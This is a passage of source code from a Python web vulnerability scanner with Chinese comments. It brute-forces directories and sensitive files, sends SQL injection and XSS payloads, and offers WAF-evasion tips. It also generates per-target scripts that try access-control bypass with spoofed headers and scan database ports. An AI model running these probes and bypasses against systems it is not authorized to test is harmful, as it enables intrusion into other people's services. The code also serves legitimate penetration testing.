        if any("CloudFlare" in t for t in waf_types):

            tips.append("CloudFlare: 使用分块传输、编码混淆、寻找源站IP绕过。")

        if any("AWS" in t for t in waf_types):

            tips.append("AWS WAF: 可利用规则配置不当绕过，尝试大小写混合、参数污染。")

        if any("ModSecurity" in t for t in waf_types):

            tips.append("ModSecurity: 使用SQLmap的tamper脚本（space2comment, equaltolike等）。")

        if any("Imperva" in t for t in waf_types):

            tips.append("Imperva: 可尝试HTTP参数污染（HPP）和协议级绕过。")

        if not tips:

            tips.append("建议通用绕过方法：编码转换、分块传输、大小写混合、注释混淆。")

        return tips



    def scan_directories(self):

        """目录爆破扫描"""

        self._log("开始目录爆破扫描...")

        if self.is_stopped():

            self._log("目录扫描被中止", "WARN")

            return

        

        http_info = self.results.get("http_info", {})

        if not http_info:

            self._log("无HTTP信息，跳过目录扫描", "WARN")

            return

        

        scheme = next(iter(http_info))

        base_url = f"{scheme}://{self.domain}"

        found_dirs = []

        found_files = []

        

        def check_path(path):

            if self.is_stopped():

                return None

            try:

                url = f"{base_url}/{path}"

                resp = self.session.get(url, timeout=8, allow_redirects=False)

                if resp.status_code in [200, 201, 204, 301, 302, 307, 308]:

                    # 检查是否是真实存在的路径（非404页面）

                    if resp.status_code < 400:

                        content_len = len(resp.text)

                        # 检查目录列表

                        is_dir_listing = any(sig in resp.text for sig in DIRECTORY_LISTING_SIGNATURES)

                        return {

                            "path": path,

                            "url": url,

                            "status": resp.status_code,

                            "size": content_len,

                            "title": self._extract_title(resp.text)[:50],

                            "dir_listing": is_dir_listing

                        }

            except Exception:

                pass

            return None

        

        # 扫描目录和文件

        all_paths = list(set(DIR_WORDLIST + SENSITIVE_FILES))[:300]  # 限制数量避免太慢

        with ThreadPoolExecutor(max_workers=30) as executor:

            futures = {executor.submit(check_path, p): p for p in all_paths}

            for future in as_completed(futures):

                if self.is_stopped():

                    self._log("目录扫描被中止", "WARN")

                    break

                result = future.result()

                if result:

                    if result["dir_listing"]:

                        found_dirs.append(result)

                        self._log(f"发现目录列表漏洞: {result['url']} (状态:{result['status']})", "WARN")

                        self._add_vulnerability({

                            "type": "Directory Listing",

                            "severity": "中危",

                            "cvss": 5.3,

                            "detail": f"路径: {result['path']}, 大小: {result['size']} bytes",

                            "url": result["url"],

                            "proof": f"状态码 {result['status']} - 目录可直接浏览"

                        })

                    elif any(s in result["path"] for s in [".git", ".svn", ".env", "config", "backup", "dump", ".sql"]):

                        found_files.append(result)

                        self._log(f"发现敏感文件: {result['url']} (状态:{result['status']})", "WARN")

                        # 根据文件类型判断严重程度

                        if ".git" in result["path"]:

                            severity, cvss = "超高危", 9.8

                        elif ".env" in result["path"] or "config" in result["path"]:

                            severity, cvss = "高危", 7.5

                        elif ".sql" in result["path"] or "dump" in result["path"]:

                            severity, cvss = "超高危", 9.1

                        else:

                            severity, cvss = "高危", 6.5

                        self._add_vulnerability({

                            "type": "Sensitive File Exposure",

                            "severity": severity,

                            "cvss": cvss,

                            "detail": f"敏感文件暴露: {result['path']}",

                            "url": result["url"],

                            "proof": f"状态码 {result['status']} - 可直接访问"

                        })

                    else:

                        found_dirs.append(result)

                        self._log(f"发现路径: {result['url']} (状态:{result['status']})")

        

        self.results["discovered_paths"] = found_dirs + found_files

        self._log(f"目录扫描完成，发现 {len(found_dirs)} 个目录，{len(found_files)} 个敏感文件")



    def detect_sensitive_info(self):

        """检测页面中的敏感信息泄露"""

        self._log("开始敏感信息泄露检测...")

        if self.is_stopped():

            self._log("敏感信息检测被中止", "WARN")

            return

        

        http_info = self.results.get("http_info", {})

        if not http_info:

            return

        

        scheme = next(iter(http_info))

        base_url = f"{scheme}://{self.domain}"

        

        # 要检测的页面列表

        pages_to_check = [base_url]

        # 添加一些常见页面

        common_pages = ["/login", "/register", "/api", "/contact", "/about", "/robots.txt"]

        for page in common_pages:

            pages_to_check.append(base_url + page)

        

        import re

        all_findings = {}

        

        for page_url in pages_to_check:

            if self.is_stopped():

                self._log("敏感信息检测被中止", "WARN")

                break

            try:

                resp = self.session.get(page_url, timeout=8)

                text = resp.text

                for pattern_name, pattern_info in SENSITIVE_PATTERNS.items():

                    matches = re.findall(pattern_info["pattern"], text)

                    if matches:

                        if pattern_name not in all_findings:

                            all_findings[pattern_name] = {

                                "matches": set(),

                                "info": pattern_info,

                                "urls": []

                            }

                        for m in matches[:5]:  # 每种类型最多5个

                            match_str = str(m) if isinstance(m, str) else str(m[0])

                            # 脱敏处理，只显示前几位

                            if len(match_str) > 10:

                                masked = match_str[:4] + "****" + match_str[-4:]

                            else:

                                masked = match_str[:2] + "****"

                            all_findings[pattern_name]["matches"].add(masked)

                        all_findings[pattern_name]["urls"].append(page_url)

            except Exception:

                pass

        

        # 添加发现的敏感信息到漏洞列表

        for pattern_name, finding in all_findings.items():

            info = finding["info"]

            matches_list = list(finding["matches"])[:3]

            self._log(f"发现敏感信息泄露 [{pattern_name}]: {', '.join(matches_list)}", "WARN")

            self._add_vulnerability({

                "type": f"Sensitive Information Disclosure - {info['description']}",

                "severity": info["severity"],

                "cvss": info["cvss"],

                "detail": f"发现 {len(finding['matches'])} 处泄露: {', '.join(matches_list)}",

                "url": finding["urls"][0],

                "proof": f"正则匹配到 {pattern_name} 模式"

            })

        

        self.results["sensitive_info"] = {

            k: {"count": len(v["matches"]), "samples": list(v["matches"])[:3]}

            for k, v in all_findings.items()

        }

        self._log(f"敏感信息检测完成，发现 {len(all_findings)} 类泄露")



    def check_security_headers(self):

        """检测安全响应头缺失"""

        self._log("开始安全响应头检测...")

        if self.is_stopped():

            self._log("安全头检测被中止", "WARN")

            return

        

        http_info = self.results.get("http_info", {})

        if not http_info:

            return

        

        scheme = next(iter(http_info))

        base_url = f"{scheme}://{self.domain}"

        

        try:

            resp = self.session.get(base_url, timeout=10)

            headers = {k.lower(): v for k, v in resp.headers.items()}

            

            missing_headers = []

            for header_name, header_info in SECURITY_HEADERS.items():

                if header_name.lower() not in headers:

                    missing_headers.append({

                        "header": header_name,

                        "severity": header_info["severity"],

                        "cvss": header_info["cvss"],

                        "description": header_info["description"]

                    })

                    self._log(f"缺少安全头: {header_name} - {header_info['description']}", "WARN")

            

            # 将缺失的安全头作为漏洞添加

            for mh in missing_headers:

                self._add_vulnerability({

                    "type": f"Missing Security Header - {mh['header']}",

                    "severity": mh["severity"],

                    "cvss": mh["cvss"],

                    "detail": mh["description"],

                    "url": base_url,

                    "proof": f"响应头中未找到 {mh['header']}"

                })

            

            self.results["security_headers"] = {

                "missing": missing_headers,

                "present": {k: v for k, v in resp.headers.items() if k.lower() in [h.lower() for h in SECURITY_HEADERS]}

            }

            self._log(f"安全头检测完成，缺失 {len(missing_headers)} 个")

        except Exception as e:

            self._log(f"安全头检测失败: {e}", "WARN")



    def light_vuln_scan(self):

        """轻量级漏洞扫描（SQL注入、XSS、目录爆破、敏感信息）"""

        self._log("开始综合漏洞扫描...")

        

        # 1. 目录爆破和敏感文件检测

        self.scan_directories()

        

        # 2. 敏感信息泄露检测

        self.detect_sensitive_info()

        

        # 3. 安全响应头检测

        self.check_security_headers()

        

        # 4. SQL注入和XSS检测

        self._log("开始注入漏洞探测...")

        test_urls = []

        http_info = self.results.get("http_info", {})

        for scheme, info in http_info.items():

            url = info.get("final_url", f"{scheme}://{self.domain}")

            parsed = urlparse(url)

            if parsed.query:

                test_urls.append(url)

            common_params = ["id=1", "page=1", "cat=1", "q=test", "user=admin", "search=test"]

            for param in common_params:

                base = url.split('?')[0] if '?' in url else url

                test_urls.append(f"{base}?{param}")

        test_urls = list(set(test_urls))

        

        if test_urls:

            with ThreadPoolExecutor(max_workers=10) as executor:

                futures = []

                for url in test_urls[:5]:  # 限制URL数量

                    for payload in SQLI_PAYLOADS[:3]:

                        futures.append(executor.submit(self._test_sqli, url, payload))

                    for payload in XSS_PAYLOADS[:2]:

                        futures.append(executor.submit(self._test_xss, url, payload))

                for future in as_completed(futures):

                    result = future.result()

                    if result:

                        self._add_vulnerability(result)

                        self._log(f"发现漏洞: {result['type']} (CVSS:{result['cvss']}) - {result['detail']}", "WARN")

        

        # 5. 错误响应反向漏洞探测

        self.error_based_vuln_scan()

        

        # 6. 权限探测

        self.auth_bypass_scan()

        

        # 7. 后台探测

        self.admin_panel_scan()

        

        # 8. 数据库探测

        self.database_probe()

        

        # 9. 逆向探测

        self.reverse_probe()

        

        self._log(f"综合漏洞扫描完成，共发现 {len(self.results['vulnerabilities'])} 个漏洞")



    def _test_sqli(self, url, payload):

        """SQL注入检测"""

        try:

            if '?' not in url:

                return None

            base, qs = url.split('?', 1)

            params = qs.split('&')

            for i, p in enumerate(params):

                if '=' in p:

                    k, v = p.split('=', 1)

                    # 测试逻辑：布尔型 - 1=1 和 1=2 结果应不同

                    true_payload = f"{k}={v}' AND '1'='1"

                    false_payload = f"{k}={v}' AND '1'='2"

                    

                    resp_true = self.session.get(f"{base}?{'&'.join(params[:i] + [true_payload] + params[i+1:])}", timeout=8)

                    resp_false = self.session.get(f"{base}?{'&'.join(params[:i] + [false_payload] + params[i+1:])}", timeout=8)

                    

                    # 如果两个响应明显不同，可能存在布尔注入

                    if abs(len(resp_true.text) - len(resp_false.text)) > 50:

                        return {

                            "type": "SQL Injection (布尔型)",

                            "severity": "高危",

                            "cvss": 8.1,

                            "detail": f"参数 {k} 存在布尔注入，1=1和1=2响应长度差异 {abs(len(resp_true.text) - len(resp_false.text))} bytes",

                            "url": url,

                            "proof": f"1=1长度:{len(resp_true.text)}, 1=2长度:{len(resp_false.text)}"

                        }

                    

                    # 错误信息检测

                    db_errors = ["sql syntax", "mysql_fetch", "mysql_error", "oracle.jdbc", "postgresql", "sqlite", "unclosed quotation", "odbc", "jdbc", "sqlserver"]

                    quote_char = "'"

                    error_payload = f"{k}={v}{quote_char}"

                    error_resp = self.session.get(f"{base}?{'&'.join(params[:i] + [error_payload] + params[i+1:])}", timeout=8)

                    if any(err in error_resp.text.lower() for err in db_errors):

                        return {

                            "type": "SQL Injection (错误型)",

                            "severity": "高危",

                            "cvss": 8.6,

                            "detail": f"参数 {k} 触发数据库错误信息",

                            "url": url,

                            "proof": f"响应包含数据库错误关键字"

                        }

                    break

        except Exception:

            pass

        return None



    def _test_xss(self, url, payload):

        """XSS反射检测"""

        try:

            if '?' not in url:

                return None

            base, qs = url.split('?', 1)

            params = qs.split('&')

            for i, p in enumerate(params):

                if '=' in p:

                    k, v = p.split('=', 1)

                    test_val = f"{k}={payload}"

                    test_url = f"{base}?{'&'.join(params[:i] + [test_val] + params[i+1:])}"

                    resp = self.session.get(test_url, timeout=8)

                    # 更严格的检测：payload在响应中且不在script标签的src/href中

                    if payload in resp.text:

                        # 检查是否在JS上下文或HTML上下文中被反射

                        import re

                        # 简单的上下文检查

                        html_context = re.search(r'[<>"\'][^<>]*' + re.escape(payload[:10]), resp.text)

                        if html_context:

                            return {

                                "type": "Cross-Site Scripting (反射型)",

                                "severity": "高危",

                            "cvss": 7.1,

                            "detail": f"参数 {k} 存在XSS，payload在HTML上下文中被反射",

                                "url": test_url,

                                "proof": f"payload: {payload[:30]}..."

                            }

                    break

        except Exception:

            pass

        return None



    def error_based_vuln_scan(self):

        """基于错误响应的反向漏洞探测

        通过发送恶意payload触发应用程序错误，

        从错误响应中提取漏洞信息

        使用多线程并发加速探测

        """

        self._log("开始错误响应反向漏洞探测...")

        if self.is_stopped():

            self._log("错误探测被中止", "WARN")

            return

        

        http_info = self.results.get("http_info", {})

        if not http_info:

            self._log("无HTTP信息，跳过错误探测", "WARN")

            return

        

        scheme = next(iter(http_info))

        base_url = f"{scheme}://{self.domain}"

        

        error_responses = []

        detected_vulns = []

        import threading

        error_lock = threading.Lock()

        

        # 精简版端点列表 - 只保留最常见的

        trigger_endpoints = [

            "/", "/api", "/search", "/login",

            "/admin", "/user", "/upload", "/download",

        ]

        

        # 精简payload - 每种类型只取最经典的2个

        test_payloads = {}

        for vtype, payloads in ERROR_TRIGGER_PAYLOADS.items():

            test_payloads[vtype] = payloads[:2]

        

        total_tasks = len(trigger_endpoints) * len(test_payloads) * 2  # GET + POST

        self._log(f"错误探测计划: {len(trigger_endpoints)}个端点 × {len(test_payloads)}种类型 × 2方法 = {total_tasks}个请求")

        

        from concurrent.futures import ThreadPoolExecutor, as_completed

        

        def probe_single(endpoint, vuln_type, payload, method="GET"):

            if self.is_stopped():

                return None

            try:

                if method == "GET":

                    test_url = f"{base_url}{endpoint}?test={requests.utils.quote(payload)}"

                    resp = self.session.get(test_url, timeout=5, allow_redirects=False)

                else:

                    test_url = f"{base_url}{endpoint}"

                    resp = self.session.post(

                        test_url,

                        json={"data": payload, "query": payload},

                        timeout=5,

                        allow_redirects=False

                    )

                

                if resp.status_code >= 400:

                    return {

                        "url": test_url,

                        "status": resp.status_code,

                        "body": resp.text[:1500],

                        "headers": dict(resp.headers),

                        "payload_type": vuln_type,

                        "payload": payload,

                        "method": method

                    }

            except:

                pass

            return None

        

        # 构建所有任务

        tasks = []

        for endpoint in trigger_endpoints:

            for vuln_type, payloads in test_payloads.items():

                for payload in payloads:

                    tasks.append((endpoint, vuln_type, payload, "GET"))

                    tasks.append((endpoint, vuln_type, payload, "POST"))

        

        # 多线程并发探测

        completed = 0

        with ThreadPoolExecutor(max_workers=20) as executor:

            futures = {executor.submit(probe_single, *task): task for task in tasks}

            for future in as_completed(futures):

                if self.is_stopped():

                    for f in futures:

                        f.cancel()

                    break

                result = future.result()

                completed += 1

                if completed % 20 == 0:

                    self._log(f"错误探测进度: {completed}/{len(tasks)}")

                if result:

                    with error_lock:

                        error_responses.append(result)

        

        # 3. 分析错误响应中的漏洞指示器

        import re

        for error_resp in error_responses:

            if self.is_stopped():

                break

            body = error_resp.get("body", "")

            status = error_resp.get("status", 0)

            

            for indicator_name, indicator_info in ERROR_VULN_INDICATORS.items():

                matched = False

                matched_patterns = []

                

                for pattern in indicator_info["patterns"]:

                    try:

                        if re.search(pattern, body, re.IGNORECASE):

                            matched = True

                            matched_patterns.append(pattern)

                            break

                    except:

                        pass

                

                if matched:

                    vuln = {

                        "type": indicator_info["vuln_type"],

                        "severity": indicator_info["severity"],

                        "cvss": indicator_info["cvss"],

                        "detail": f"{indicator_info['description']} - 触发Payload类型: {error_resp.get('payload_type', 'unknown')}",

                        "url": error_resp.get("url", ""),

                        "proof": f"HTTP {status} 响应匹配到模式: {matched_patterns[0] if matched_patterns else 'N/A'}",

                        "trigger_payload": error_resp.get("payload", "")

                    }

                    

                    if not any(v["type"] == vuln["type"] and v["url"] == vuln["url"] for v in detected_vulns):

                        detected_vulns.append(vuln)

                        self._log(f"通过错误响应发现漏洞: {vuln['type']} (CVSS:{vuln['cvss']})", "WARN")

        

        # 4. 特殊状态码分析

        status_code_vulns = self._analyze_status_codes(error_responses)

        detected_vulns.extend(status_code_vulns)

        

        # 5. 添加检测到的漏洞

        for vuln in detected_vulns:

            if not any(v["type"] == vuln["type"] and v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):

                self._add_vulnerability(vuln)

        

        self.results["error_based_scan"] = {

            "error_responses_count": len(error_responses),

            "detected_vulns": len(detected_vulns),

            "sample_errors": [{"url": e["url"], "status": e["status"], "payload_type": e.get("payload_type")} for e in error_responses[:5]]

        }

        

        self._log(f"错误响应探测完成，分析了 {len(error_responses)} 个错误响应，发现 {len(detected_vulns)} 个漏洞")

        

        # 6. 保存探测脚本到文件

        try:

            self._save_vuln_scan_scripts(error_responses, detected_vulns)

        except Exception as e:

            self._log(f"保存探测脚本失败: {e}", "WARN")



    def _analyze_status_codes(self, error_responses):

        """分析HTTP状态码发现潜在漏洞"""

        vulns = []

        

        for resp in error_responses:

            status = resp.get("status", 0)

            url = resp.get("url", "")

            

            # 401/403 绕过检测

            if status == 403:

                vulns.append({

                    "type": "Potential Access Control Bypass",

                    "severity": "中危",

                    "cvss": 5.0,

                    "detail": "端点返回403禁止访问，可能存在访问控制绕过",

                    "url": url,

                    "proof": "HTTP 403 Forbidden"

                })

            

            # 500 内部错误 - 可能存在注入

            elif status == 500:

                vulns.append({

                    "type": "Potential Server-Side Injection",

                    "severity": "高危",

                    "cvss": 7.5,

                    "detail": "Payload触发500内部服务器错误，可能存在服务端注入漏洞",

                    "url": url,

                    "proof": "HTTP 500 Internal Server Error"

                })

        

        return vulns



    def _save_vuln_scan_scripts(self, error_responses=None, detected_vulns=None):

        """将所有探测结果和脚本保存到文件



        保存内容：

        1. 错误响应反向探测结果和脚本

        2. 权限探测结果和脚本

        3. 后台探测结果和脚本

        4. 数据库探测结果和脚本

        5. 逆向探测结果和脚本

        """

        import os

        from datetime import datetime



        scripts_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "vuln_scripts")

        os.makedirs(scripts_dir, exist_ok=True)



        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")



        # 1. 保存完整探测结果JSON

        result_file = os.path.join(scripts_dir, f"scan_{self.domain}_{timestamp}.json")

        scan_data = {

            "scan_time": datetime.now().isoformat(),

            "domain": self.domain,

            "error_responses": error_responses or [],

            "detected_vulnerabilities": detected_vulns or [],

            "auth_scan": self.results.get("auth_scan", {}),

            "admin_panels": self.results.get("admin_panels", []),

            "database_services": self.results.get("database_services", []),

            "reverse_probe": self.results.get("reverse_probe", {}),

            "payloads_used": ERROR_TRIGGER_PAYLOADS

        }



        try:

            with open(result_file, 'w', encoding='utf-8') as f:

                json.dump(scan_data, f, ensure_ascii=False, indent=2)

            self._log(f"探测结果已保存: {result_file}")

        except Exception as e:

            self._log(f"保存探测结果失败: {e}", "ERROR")



        # 2. 生成综合探测脚本 (Python)

        script_file = os.path.join(scripts_dir, f"probe_{self.domain}_{timestamp}.py")



        admin_panels = self.results.get("admin_panels", [])

        db_services = self.results.get("database_services", [])

        reverse_data = self.results.get("reverse_probe", {})



        admin_paths_str = ", ".join(['"' + p["path"] + '"' for p in admin_panels[:20]])

        db_ports_str = ", ".join([str(d.get("port", "N/A")) for d in db_services if d.get("port")])

        leak_paths_str = ", ".join(['"' + l["path"] + '"' for l in reverse_data.get("source_leaks", [])[:15]])

        map_paths_str = ", ".join(['"' + m["path"] + '"' for m in reverse_data.get("source_maps", [])[:10]])

        debug_paths_str = ", ".join(['"' + d["path"] + '"' for d in reverse_data.get("debug_interfaces", [])[:10]])

        backup_paths_str = ", ".join(['"' + b["path"] + '"' for b in reverse_data.get("backup_files", [])[:10]])



        script_lines = [

            '#!/usr/bin/env python3',

            '# -*- coding: utf-8 -*-',

            '"""',

            '================================================================================',

            '灴螃蟹 - 综合漏洞探测脚本',

            f'目标: {self.domain}',

            f'生成时间: {datetime.now().isoformat()}',

            '================================================================================',

            '包含探测模块:',

            '  [1] 错误响应反向探测 (SQL注入、XSS、路径遍历、命令注入、模板注入)',

            '  [2] 权限探测 (未授权访问、Header绕过)',

            '  [3] 后台探测 (管理面板识别)',

            '  [4] 数据库探测 (端口扫描、管理界面)',

            '  [5] 逆向探测 (源码泄露、SourceMap、二进制文件、调试接口、备份文件)',

            '================================================================================',

            '"""',

            '',

            'import requests',

            'import re',

            'import sys',

            'import socket',

            'import json',

            'from concurrent.futures import ThreadPoolExecutor, as_completed',

            '',

            '# 禁用SSL警告',

            'requests.packages.urllib3.disable_warnings()',

            '',

            '# --- 配置 ---',

            f'TARGET = "{self.domain}"',

            'BASE_URL = "http://" + TARGET  # 可根据需要修改为 https',

            '',

            f'detected_admin_panels = [{admin_paths_str}]',

            f'detected_db_ports = [{db_ports_str}]',

            f'detected_leak_paths = [{leak_paths_str}]',

            f'detected_map_paths = [{map_paths_str}]',

            f'detected_debug_paths = [{debug_paths_str}]',

            f'detected_backup_paths = [{backup_paths_str}]',

            '',

            '# --- Payload字典 ---',

            f'ERROR_PAYLOADS = {repr(ERROR_TRIGGER_PAYLOADS)}',

            '',

            '# --- 绕过Header ---',

            'BYPASS_HEADERS = [',

            '    {"X-Original-URL": "/admin"},',

            '    {"X-Rewrite-URL": "/admin"},',

            '    {"X-Forwarded-For": "127.0.0.1"},',

            '    {"X-Real-IP": "127.0.0.1"},',

            '    {"X-Remote-IP": "127.0.0.1"},',

            '    {"X-Client-IP": "127.0.0.1"},',

            '    {"X-Custom-IP-Authorization": "127.0.0.1"},',

            '    {"Client-IP": "127.0.0.1"},',

            '    {"X-Forwarded-Host": "localhost"},',

            '    {"X-HTTP-Host-Override": "localhost"},',

            '    {"X-Remote-User": "admin"},',

            ']',

            '',

            '# --- 数据库端口 ---',

            'DB_PORTS = {',

            '    3306: "MySQL", 3307: "MySQL(Alt)", 5432: "PostgreSQL",',

            '    1433: "MSSQL", 1521: "Oracle", 27017: "MongoDB",',

            '    6379: "Redis", 9200: "Elasticsearch", 11211: "Memcached"',

            '}',

            '',

            'session = requests.Session()',

            'session.verify = False',

            'session.timeout = 10',

            '',

            '# ============================================================',

            '# 模块1: 错误响应反向探测',

            '# ============================================================',

            'def error_probe(endpoint="/", payload_type="sqli"):',

            '    """发送恶意payload触发错误，分析响应"""',

            '    print(f"\n[错误探测] 端点: {endpoint} | 类型: {payload_type}")',

            '    payloads = ERROR_PAYLOADS.get(payload_type, [])',

            '    findings = []',

            '    for payload in payloads[:3]:',

            '        try:',

            '            url = f"{BASE_URL}{endpoint}?test={requests.utils.quote(payload)}"',

            '            resp = session.get(url, timeout=8, allow_redirects=False)',

            '            if resp.status_code >= 400:',

            '                print(f"  [!] GET {resp.status_code} | {payload[:40]}")',

            '                if re.search(r"SQL syntax|mysql_|ORA-[0-9]|PostgreSQL.*ERROR", resp.text, re.I):',

            '                    print(f"  [!!!] 发现SQL注入错误特征!")',

            '                    findings.append({"type": "SQLi", "url": url, "payload": payload})',

            '                if re.search(r"Traceback|Exception in thread|java\.lang\.|Fatal error:", resp.text, re.I):',

            '                    print(f"  [!!!] 发现堆栈跟踪泄露!")',

            '                    findings.append({"type": "StackTrace", "url": url})',

            '                if re.search(r"/var/www/|/home/[^/]+/|[C-Z]:\\", resp.text):',

            '                    print(f"  [!!!] 发现路径泄露!")',

            '                    findings.append({"type": "PathDisclosure", "url": url})',

            '            try:',

            '                post_resp = session.post(f"{BASE_URL}{endpoint}", json={"data": payload}, timeout=8)',

            '                if post_resp.status_code >= 400:',

            '                    print(f"  [!] POST {post_resp.status_code} | {payload[:40]}")',

            '            except:',

            '                pass',

            '        except Exception as e:',

            '            print(f"  [-] 请求失败: {e}")',

            '    return findings',

            '',

            '# ============================================================',

            '# 模块2: 权限探测',

            '# ============================================================',

            'def auth_probe(endpoint="/admin"):',

            '    """探测未授权访问和权限绕过"""',

            '    print(f"\n[权限探测] 端点: {endpoint}")',

            '    url = f"{BASE_URL}{endpoint}"',

            '    try:',

            '        resp = session.get(url, timeout=8, allow_redirects=False)',

            '        print(f"  直接访问: HTTP {resp.status_code}")',

            '        if resp.status_code == 200:',

            '            print(f"  [!!!] 未授权访问! 无需认证即可访问 {endpoint}")',

            '            return True',

            '        if resp.status_code in [401, 403]:',

            '            for header in BYPASS_HEADERS:',

            '                try:',

            '                    bypass_resp = session.get(url, headers=header, timeout=8, allow_redirects=False)',

            '                    hname = list(header.keys())[0]',

            '                    if bypass_resp.status_code == 200:',

            '                        print(f"  [!!!] Header绕过成功! {hname} -> 200 OK")',

            '                        return True',

            '                except:',

            '                    pass',

            '    except Exception as e:',

            '        print(f"  [-] 请求失败: {e}")',

            '    return False',

            '',

            '# ============================================================',

            '# 模块3: 后台探测',

            '# ============================================================',

            'def admin_probe(path="/admin"):',

            '    """探测后台管理面板"""',

            '    print(f"\n[后台探测] 路径: {path}")',

            '    url = f"{BASE_URL}{path}"',

            '    try:',

            '        resp = session.get(url, timeout=8, allow_redirects=False)',

            '        if resp.status_code in [200, 301, 302, 401, 403]:',

            '            title = re.search(r"<title>(.*?)</title>", resp.text, re.I|re.S)',

            '            title = title.group(1).strip() if title else "N/A"',

            '            print(f"  状态: {resp.status_code} | 标题: {title[:40]}")',

            '            if resp.status_code == 200:',

            '                login_kws = ["login", "admin", "sign in", "密码", "登录", "管理", "后台"]',

            '                is_login = any(kw in title.lower() or kw in resp.text.lower()[:800] for kw in login_kws)',

            '                if is_login:',

            '                    print(f"  [!!!] 发现登录页面!")',

            '            return True',

            '    except Exception as e:',

            '        print(f"  [-] 请求失败: {e}")',

            '    return False',

            '',

            '# ============================================================',

            '# 模块4: 数据库探测',

            '# ============================================================',

            'def db_port_probe(port, db_name):',

            '    try:',

            '        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)',

            '        sock.settimeout(3)',

            '        result = sock.connect_ex((TARGET, port))',

            '        sock.close()',

            '        if result == 0:',

            '            print(f"  [!!!] 端口 {port} 开放 - {db_name}")',

            '            return True',

            '    except:',

            '        pass',

            '    return False',

            '',

            'def db_http_probe(path="/phpmyadmin"):',

            '    """探测数据库管理界面"""',

            '    print(f"\n[数据库探测] 路径: {path}")',

            '    url = f"{BASE_URL}{path}"',

            '    try:',

            '        resp = session.get(url, timeout=8, allow_redirects=False)',

            '        if resp.status_code in [200, 401]:',

            '            print(f"  [!!!] 发现数据库管理界面: {path} (HTTP {resp.status_code})")',

            '            return True',

            '    except:',

            '        pass',

            '    return False',

            '',

            '# ============================================================',

            '# 模块5: 逆向探测',

            '# ============================================================',

            'def reverse_probe_path(path, category="leak"):',

            '    url = f"{BASE_URL}/{path}"',

            '    try:',

            '        resp = session.get(url, timeout=8, allow_redirects=False)',

            '        if resp.status_code == 200 and len(resp.text) > 0:',

            '            print(f"  [!!!] 发现{category}: {path} ({len(resp.text)} bytes)")',

            '            return True',

            '    except:',

            '        pass',

            '    return False',

            '',

            'def js_secret_probe(js_url):',

            '    try:',

            '        resp = session.get(js_url, timeout=8)',

            '        patterns = {',
            '            "api_key": r"api[_\\-]?key\\s*[:=]\\s*[\'\\"]?[a-zA-Z0-9_-]{16,}",',
            '            "aws_key": r"AKIA[0-9A-Z]{16}",',
            '            "firebase": r"AIza[0-9A-Za-z_-]{35}",',
            '            "private_key": r"-----BEGIN (?:RSA |DSA |EC )?PRIVATE KEY-----",',
            '        }',

            '        found = False',

            '        for name, pattern in patterns.items():',

            '            if re.search(pattern, resp.text):',

            '                print(f"  [!!!] JS中发现硬编码 {name}: {js_url}")',

            '                found = True',

            '        return found',

            '    except:',

            '        pass',

            '    return False',

            '',

            '# ============================================================',

            '# 主程序',

            '# ============================================================',

            'def main():',

            '    if len(sys.argv) > 1:',

            '        target = sys.argv[1]',

            '    else:',

            '        target = TARGET',

            '    print("="*70)',

            '    print(f"灴螃蟹综合漏洞探测脚本")',

            '    print(f"目标: {target}")',

            '    print("="*70)',

            '    # 模块1: 错误响应探测',

            '    print("\n" + "="*70)',

            '    print("[模块1] 错误响应反向探测")',

            '    print("="*70)',

            '    for endpoint in ["/", "/api", "/login", "/search"]:',

            '        for ptype in ["sqli", "xss", "path_traversal", "command_injection", "template_injection"]:',

            '            error_probe(endpoint, ptype)',

            '    # 模块2: 权限探测',

            '    print("\n" + "="*70)',

            '    print("[模块2] 权限探测")',

            '    print("="*70)',

            '    for path in ["/admin", "/api/admin", "/dashboard", "/manage", "/wp-admin"]:',

            '        auth_probe(path)',

            '    # 模块3: 后台探测',

            '    print("\n" + "="*70)',

            '    print("[模块3] 后台探测")',

            '    print("="*70)',

            '    for path in detected_admin_panels or ["/admin", "/login", "/wp-login.php", "/phpmyadmin"]:',

            '        admin_probe(path)',

            '    # 模块4: 数据库探测',

            '    print("\n" + "="*70)',

            '    print("[模块4] 数据库探测")',

            '    print("="*70)',

            '    print("[端口扫描]")',

            '    for port, name in DB_PORTS.items():',

            '        db_port_probe(port, name)',

            '    print("\n[管理界面探测]")',

            '    for path in ["/phpmyadmin", "/pma", "/pgadmin", "/mongo", "/redis", "/elasticsearch"]:',

            '        db_http_probe(path)',

            '    # 模块5: 逆向探测',

            '    print("\n" + "="*70)',

            '    print("[模块5] 逆向探测")',

            '    print("="*70)',

            '    print("[源码泄露探测]")',

            '    for path in (detected_leak_paths or [".git/config", ".env", "web.config", "config.php"]):',

            '        reverse_probe_path(path, "源码泄露")',

            '    print("\n[SourceMap探测]")',

            '    for path in (detected_map_paths or ["main.js.map", "app.js.map", "bundle.js.map"]):',

            '        reverse_probe_path(path, "SourceMap")',

            '    print("\n[调试接口探测]")',

            '    for path in (detected_debug_paths or ["phpinfo.php", "actuator", "debug", "trace.axd"]):',

            '        reverse_probe_path(path, "调试接口")',

            '    print("\n[备份文件探测]")',

            '    for path in (detected_backup_paths or ["index.php.bak", "config.php~", ".env.save"]):',

            '        reverse_probe_path(path, "备份文件")',

            '    print("\n" + "="*70)',

            '    print("[+] 所有探测完成")',

            '    print("="*70)',

            '',

            'if __name__ == "__main__":',

            '    main()',

            ''

        ]

        script_content = "\n".join(script_lines)



        try:

            with open(script_file, 'w', encoding='utf-8') as f:

                f.write(script_content)

            self._log(f"综合探测脚本已生成: {script_file}")

        except Exception as e:

            self._log(f"生成探测脚本失败: {e}", "ERROR")



        # 3. 生成Bash快速验证脚本

        bash_script = os.path.join(scripts_dir, f"quick_test_{self.domain}_{timestamp}.sh")



        admin_lines = []

        if admin_panels:

            for p in admin_panels[:10]:

                admin_lines.append(f'    echo "  [+] 测试: {p["path"]}"; curl -s -o /dev/null -w "%{{http_code}}" "$BASE_URL{p["path"]}" | xargs -I{{}} echo "    状态: {{}}"')

        else:

            admin_lines.append('    echo "  [+] 测试: /admin"; curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/admin" | xargs -I{} echo "    状态: {}"')

        admin_loop = "\n".join(admin_lines)



        leak_lines = []

        if reverse_data.get("source_leaks"):

            for l in reverse_data["source_leaks"][:10]:

